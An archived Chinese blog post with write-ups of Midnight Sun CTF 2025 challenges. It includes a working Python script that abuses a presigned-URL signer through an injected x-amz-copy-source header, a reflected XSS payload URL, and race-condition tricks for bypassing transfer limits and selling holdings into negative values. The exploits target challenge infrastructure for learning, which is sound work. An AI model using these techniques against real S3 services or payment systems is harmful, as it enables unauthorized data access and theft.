---
title: midnight sun ctf 2025 wp
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/midnight-sun-ctf-2025-wp
published_at: '2025-05-18'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: web shot host 给了一个上传存储桶的网页 大致逻辑 function fread(file) { return new Promise((resolve) => { const reader = new FileReader();
  reader.o
license: 版权归原作者所有
content_hash: sha256:f428a551bc467eb848979da28da4091a33e8c179a316dc42c90d928e43d86f59
---

> **原文标题**：midnight sun ctf 2025 wp
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/midnight-sun-ctf-2025-wp>
> **发布日期**：2025-05-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-05-18*

更新于
*2025-05-
18*

作者
*ENOCH*

*13~16 分钟*
阅读

# web

## shot host

给了一个上传存储桶的网页

大致逻辑

```
function fread(file) {
    return new Promise((resolve) => {
        const reader = new FileReader();
        reader.onload = () => {
            resolve(reader.result);
        };
        reader.readAsArrayBuffer(file);
    });
}

let downloadLink;

async function getSignedLinks() {
    const imageInput = document.querySelector("#image-input");
    const file = imageInput.files[0];
    const hash = sha256(await fread(file));
    const lambdaUrl = 'https://fkrr63ahomtqkncb4jlwiao5mi0ubyqk.lambda-url.eu-north-1.on.aws/';
    const xhr = new XMLHttpRequest();
    xhr.open("GET", lambdaUrl, false);
    xhr.setRequestHeader("x-amz-content-sha256", hash);
    xhr.send(null);
    const linkRes = JSON.parse(xhr.responseText);
    const uploadRes = await await fetch(linkRes.upload, {
        method: 'PUT',
        'body': file,
        'headers': {
            'Content-Type': "image/png",
            'x-amz-content-sha256': hash
        }
    });
    imageInput.value = '';
    document.querySelector('#download-link-btn').hidden = false;
    downloadLink = linkRes.download;
    alert("Screenshot uploaded");
}

function copyToClipboard() {
    const ta = document.createElement("textarea");
    ta.textContent = downloadLink;
    document.body.appendChild(ta);
    ta.select();
    document.execCommand("copy");
    document.body.removeChild(ta);
}
```

现在访问`https://fkrr63ahomtqkncb4jlwiao5mi0ubyqk.lambda-url.eu-north-1.on.aws/`

发现会对以`x-amz-*`的请求头做出响应

会在回显中uplaod链接里加入这个请求头

正常加入额外请求头，鉴权那里会不通过

这里直接给你签名了，可以随便加

查询aws官方文档https://docs.aws.amazon.com/AmazonS3/latest/API/API_CopyObject.html

发现请求头x-amz-copy-source可以复制对象

于是有以下payload

```
#!/usr/bin/env python3
import hashlib, requests, sys, pathlib

LAMBDA = "https://fkrr63ahomtqkncb4jlwiao5mi0ubyqk.lambda-url.eu-north-1.on.aws/"

number = 1

sha = hashlib.sha256(b"").hexdigest()

j = requests.get(LAMBDA, headers={"x-amz-copy-source":f"/shot-host/{number}.png"}, timeout=10).json()

requests.put(
    j["upload"],
    headers={
        "Content-Type": "image/png",
        "x-amz-copy-source":f"/shot-host/{number}.png"
    },
    timeout=30,
).raise_for_status()

print(j["download"])
```

## **Hackchan**

管理员拥有无限money，只需要尝试让管理员处理problems的时候通过xss执行js给我们转账即可

```
      for (const word of problemWords) {
        const urlPattern = /^http:\/\/web:8000\//;
        if (urlPattern.test(word) && word !== homeOrigin) {
          const currentProblem = page.url()
          await page.goto(word);
          await page.waitForTimeout(2000);
          await page.goto(currentProblem);
        }
      }
```

当问题描述中出现的url开头是http://web:8000，bot会访问

管理员访问这个页面可以xss：`https://hackchan-mjk2mpay.ctf.pro/?action=faq&question=Do+you+have+a+press+kit+available+that+includes+company+logos+and+release+templates%3F<script>alert(1)</script>`

因为faq页面会根据我们提交的问题选择不同的模板进行渲染

这个问题对应的模板没有进行html实体化，可以xss

问题在于，当发送的钱数大于10会无法发送

> 可恶，当时已经在思考怎么绕过的时候队内的师傅已经出了这题了
>
> 以下是另一位师傅的

```
def confirm_transaction():
    with app.app_context():
        pending_transactions = Transaction.query.filter(Transaction.status == 'pending').all()
        for transaction in pending_transactions:
            if transaction.amount <= 10:
                transaction.status = 'confirmed'
            else:
                transaction.status = 'pending-manual-check'
        db.session.commit()

scheduler.add_job(id='confirm_transaction', func=confirm_transaction, trigger="interval", seconds=0.1)

def send_transaction():
    with app.app_context():
        confirmed_transactions = Transaction.query.filter(Transaction.status == 'confirmed').all()

        for transaction in confirmed_transactions:
            sender = User.query.get(transaction.sender_id)
            recipient = User.query.get(transaction.recipient_id)
            if sender and recipient:
                if sender.balance >= transaction.amount:
                    transaction.status = 'sent'
                    if not sender.is_manager:
                        sender.balance -= transaction.amount
                    recipient.balance += transaction.amount
                else:
                    transaction.status = 'rejected'
        db.session.commit()

scheduler.add_job(id='send_transaction', func=send_transaction, trigger="interval", seconds=0.13)
```

通过xss发送交易请求，发一块钱，然后正则表达式匹配交易id，再发送一个交易请求，此时POST传递前一个交易的id，并把amount改成999999999即可，需要多试几次。

# misc

## **buttcoin_trading**

打条件竞争即可

卖的时候进行条件竞争，让holdings为负数，就可以加金钱了

![](./images/01.webp)

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

D3CTF 2025 wp](/archives/d3ctf-2025-wp)
[上一篇

parloo杯2025 wp](/archives/parloo-2025-wp)
